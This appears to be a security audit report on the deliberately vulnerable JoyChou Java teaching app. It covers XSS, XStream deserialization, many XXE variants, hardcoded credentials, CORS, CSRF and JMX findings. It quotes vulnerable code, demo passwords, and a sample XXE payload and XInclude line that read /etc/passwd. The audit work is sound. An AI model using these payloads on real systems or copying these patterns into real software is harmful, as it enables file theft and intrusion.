### [HIGH] Stored Cross-Site Scripting (XSS) via Cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
- **Explanation**: The `store` method takes unsanitized user input and stores it in a cookie. The `show` method (line 57) then reads this cookie and returns it directly in the response body without encoding. An attacker can inject a malicious script via the `store` endpoint, which is then persisted and served to any user who visits `/xss/stored/show`. This is a stored XSS variant where the payload is persisted in a cookie and rendered unsanitized.

### [MEDIUM] Cookie Missing HttpOnly and Secure Flags
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-1004
- **Evidence**:
```java
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
```
- **Explanation**: The cookie is created without setting the `HttpOnly` flag (`cookie.setHttpOnly(true)`) or the `Secure` flag (`cookie.setSecure(true)`). Without `HttpOnly`, any XSS vulnerability on the site allows JavaScript to read this cookie via `document.cookie`, enabling session/data theft. Without `Secure`, the cookie is transmitted over unencrypted HTTP connections, exposing it to network interception.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Remote Code Execution via Unsafe XStream Deserialization

- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28-29`
- **CWE**: CWE-502
- **Evidence**:
```java
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The `/xstream` endpoint reads the raw HTTP request body as XML and deserializes it using XStream with `AnyTypePermission.ANY`, which explicitly permits deserialization of **any arbitrary Java class**. An attacker can craft a malicious XML payload (e.g., using `ProcessBuilder`, `java.lang.Runtime`, or known XStream gadget chains) that, when deserialized, executes arbitrary system commands on the server. Because the permission is set to `ANY`, even patched versions of XStream (≥ 1.4.11) that rely on default-deny type permissions are rendered vulnerable — the explicit `addPermission(AnyTypePermission.ANY)` call overrides all built-in security restrictions. This leads to full remote code execution with the privileges of the application server process.

## src/main/java/org/joychou/controller/XXE.java

This file is a security demonstration/teaching application (JoyChou security project) that intentionally contains vulnerable XML parsing endpoints. Despite this, the vulnerabilities are real and exploitable in the code as written.

### [CRITICAL] XML External Entity (XXE) Injection — XMLReaderFactory

- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: User-supplied XML is parsed without disabling external entity resolution. An attacker can submit a crafted XML payload with a `<!DOCTYPE>` declaration containing an external entity to read local files (e.g., `/etc/passwd`), perform SSRF, or cause denial of service via entity expansion (billion laughs attack).

---

### [CRITICAL] XML External Entity (XXE) Injection — SAXBuilder (JDOM2)

- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The JDOM2 `SAXBuilder` is instantiated with default settings that allow external entities. An attacker can inject a DOCTYPE with external entity references to exfiltrate server-side files or perform SSRF.

---

### [CRITICAL] XML External Entity (XXE) Injection — SAXReader (dom4j)

- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The dom4j `SAXReader` is used without disabling DTDs or external entities. An attacker can supply malicious XML with external entity declarations to read arbitrary files or perform SSRF.

---

### [CRITICAL] XML External Entity (XXE) Injection — SAXParser

- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The `SAXParserFactory` is created with default settings (external entities enabled). An attacker can exploit this via a crafted XML payload containing external entity references to read files or perform SSRF.

---

### [CRITICAL] XML External Entity (XXE) Injection — Apache Commons Digester

- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Apache Commons Digester parses user-supplied XML without disabling external entities. An attacker can inject DOCTYPE declarations with external entities to read local files or trigger SSRF.

---

### [CRITICAL] XML External Entity (XXE) Injection — DocumentBuilderFactory with data reflection

- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml

// 遍历xml节点name和value
StringBuilder buf = new StringBuilder();
NodeList rootNodeList = document.getChildNodes();
for (int i = 0; i < rootNodeList.getLength(); i++) {
    Node rootNode = rootNodeList.item(i);
    NodeList child = rootNode.getChildNodes();
    for (int j = 0; j < child.getLength(); j++) {
        Node node = child.item(j);
        buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
    }
}
return buf.toString();
```
- **Explanation**: This is the most dangerous variant — not only is XXE possible, but the parsed content (including resolved external entity values) is **directly returned in the HTTP response**. An attacker can read arbitrary files from the server (e.g., `/etc/passwd`, application secrets) and receive the content in the response body, making this a fully exploitable in-band XXE.

---

### [CRITICAL] XML External Entity (XXE) Injection — DocumentBuilderFactory with XInclude

- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is explicitly enabled without disabling external entities. An attacker can use XInclude directives (`<xi:include href="file:///etc/passwd"/>`) to include arbitrary files from the server filesystem. The parsed content is then processed and can be reflected.

---

### [CRITICAL] XML External Entity (XXE) Injection — SAXParserFactory-derived XMLReader

- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: A `SAXParserFactory` with default (insecure) settings is used to obtain an `XMLReader`. No features are disabled, so external entities are resolved. An attacker can exploit this for file disclosure or SSRF.

---

### [CRITICAL] XML External Entity (XXE) Injection — DocumentHelper (dom4j)

- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText()` from dom4j (versions < 2.1.1) parses XML with external entity support enabled by default. An attacker can submit a crafted XML payload with external entity declarations to read server files or perform SSRF.

---

### [HIGH] XML Injection via XMLBeam — CVE-2018-1259

- **File**: `src/main/java/org/joychou/controller/XXE.java:419-428`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
    }catch (Exception e){
        e.printStackTrace();
        return ResponseEntity.ok("error");
    }
}
```
- **Explanation**: This endpoint uses XMLBeam's `@XBRead` annotation with `@ProjectedPayload` to deserialize both JSON and XML. An attacker can send an XML payload with external entity declarations to perform XXE. The resolved entity value is reflected in the response via `user.getUserName()`, enabling in-band data exfiltration. This corresponds to CVE-2018-1259.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [CRITICAL] XML External Entity (XXE) Injection via OOXML File Upload

- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
    @PostMapping("/readxlsx")
    @ResponseBody
    public String ooxml_xxe(MultipartFile file) throws IOException {
        XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The application accepts a user-uploaded `.xlsx` (OOXML) file and parses it using `XSSFWorkbook` from Apache POI. If the `poi-ooxml` dependency is version 3.10 or below (as noted in the code comments), the underlying XML parser processes external entity declarations embedded within the OOXML file's internal XML parts (e.g., `[Content_Types].xml`). An attacker can craft a malicious `.xlsx` file containing an XXE payload to perform Server-Side Request Forgery (SSRF), read sensitive local files (e.g., `/etc/passwd`), or cause a Denial of Service. The exfiltrated data is returned to the attacker because the parsed cell values are appended to `sbResult` and returned in the HTTP response (line 73).

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via xlsx-streamer library processing untrusted file upload

- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java`:36
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The application accepts a user-uploaded file (an `.xlsx` file) and processes it using the `xlsx-streamer` library (`StreamingReader.builder().open()`). Versions of `xlsx-streamer` prior to 2.1.0 are vulnerable to XML External Entity (XXE) injection because they do not disable external entity resolution when parsing the XML components inside the `.xlsx` archive (which is a ZIP file containing XML files such as `xl/workbook.xml`).

An attacker can craft a malicious `.xlsx` file containing an XXE payload in its internal XML (e.g., in `xl/workbook.xml`). When the server parses this file, the attacker can:

1. **Read local files** on the server (e.g., `/etc/passwd`, application config files, secrets).
2. **Perform Server-Side Request Forgery (SSRF)** to reach internal services.
3. **Cause Denial of Service** via entity expansion (billion laughs attack).

**Example malicious `xl/workbook.xml` payload:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<workbook><sheets><sheet name="&xxe;" sheetId="1" r:id="rId1"/></sheets></workbook>
```

**Fix**: Update the `xlsx-streamer` dependency to version 2.1.0 or above, which properly disables external entity processing.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [CRITICAL] Hardcoded Credentials in Source Code

- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
    auth
            .inMemoryAuthentication()
            .withUser("joychou").password("joychou123").roles("USER").and()
            .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Usernames and passwords are hardcoded directly in the source code. Anyone with access to the repository (or anyone who can decompile the deployed artifact) can extract these credentials. The `admin` account has `ADMIN` role, giving full administrative access. These credentials cannot be rotated without a code change and redeployment.

---

### [HIGH] Plaintext Password Storage Without Password Encoder

- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-256
- **Evidence**:
```java
    auth
            .inMemoryAuthentication()
            .withUser("joychou").password("joychou123").roles("USER").and()
            .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: No `PasswordEncoder` bean is configured. Spring Security will either use a `NoOpPasswordEncoder` (storing and comparing passwords in plaintext) or fail to start. If plaintext comparison is used, any memory dump, log, or debug output will expose passwords directly. A `BCryptPasswordEncoder` (or similar) should be registered as a `@Bean` and used to encode passwords.

---

### [HIGH] CORS Origin Whitelist Misconfiguration — Missing Scheme

- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-942
- **Evidence**:
```java
    allowOrigins.add("joychou.org");
    allowOrigins.add("https://test.joychou.me");
```
- **Explanation**: The origin `"joychou.org"` is missing the URI scheme (`https://`). Spring Security's `CorsConfiguration.setAllowedOrigins()` requires a fully-qualified origin including scheme. This malformed entry will either be silently ignored (breaking intended CORS for `joychou.org`) or, depending on the Spring version, may cause the CORS filter to behave unpredictably. If a developer later "fixes" this by switching to `setAllowedOriginPatterns("*")` or `setAllowedOrigins("*")` with `setAllowCredentials(true)`, it would create a critical CORS misconfiguration allowing any origin to make credentialed cross-origin requests.

---

### [MEDIUM] CSRF Protection Disabled by Default

- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32`
- **CWE**: CWE-352
- **Evidence**:
```java
    @Value("${joychou.security.csrf.enabled}")
    private Boolean csrfEnabled = false;
```
- **Explanation**: The `csrfEnabled` field defaults to `false`. If the property `joychou.security.csrf.enabled` is missing from the configuration, the `@Value` injection may fail or the field initializer `false` may take effect, leaving CSRF protection entirely disabled. The `csrfRequestMatcher` returns `false` (no CSRF check) when `csrfEnabled` is `false`, meaning all state-changing requests (POST, PUT, DELETE, etc.) are unprotected against cross-site request forgery.

---

### [MEDIUM] CSRF Token Stored in Cookie with Default HttpOnly False

- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:68`
- **CWE**: CWE-1004
- **Evidence**:
```java
    .csrfTokenRepository(new CookieCsrfTokenRepository());
```
- **Explanation**: `new CookieCsrfTokenRepository()` uses default settings where `HttpOnly` is `false` and `Secure` is `false`. The CSRF token is written to a cookie readable by JavaScript (`document.cookie`). If any XSS vulnerability exists anywhere on the site, an attacker can steal the CSRF token via `document.cookie` and use it to forge authenticated requests, completely bypassing CSRF protection. The `Secure` flag being `false` also means the token cookie is transmitted over unencrypted HTTP connections.

## src/main/resources/logback-online.xml

### [MEDIUM] JMX Configurator Exposes Logback Configuration Remotely

- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-16 (Configuration)
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element registers the Logback context with the JVM's platform MBean server, allowing anyone with JMX access to modify logging configuration at runtime. An attacker with JMX connectivity (e.g., via an exposed JMX port or a co-located process) can:

1. **Redirect log output** to a remote attacker-controlled appender (e.g., `SocketAppender`), enabling data exfiltration of sensitive information being logged.
2. **Change log levels** to `DEBUG`/`TRACE` to force the application to emit sensitive data (credentials, tokens, PII) that would not normally be logged.
3. **Cause a denial of service** by misconfiguring appenders or creating resource-exhausting logging patterns.

If the JMX port is inadvertently exposed on a network-accessible interface (common in containerized or cloud deployments), this becomes remotely exploitable without authentication when JMX security is not configured.
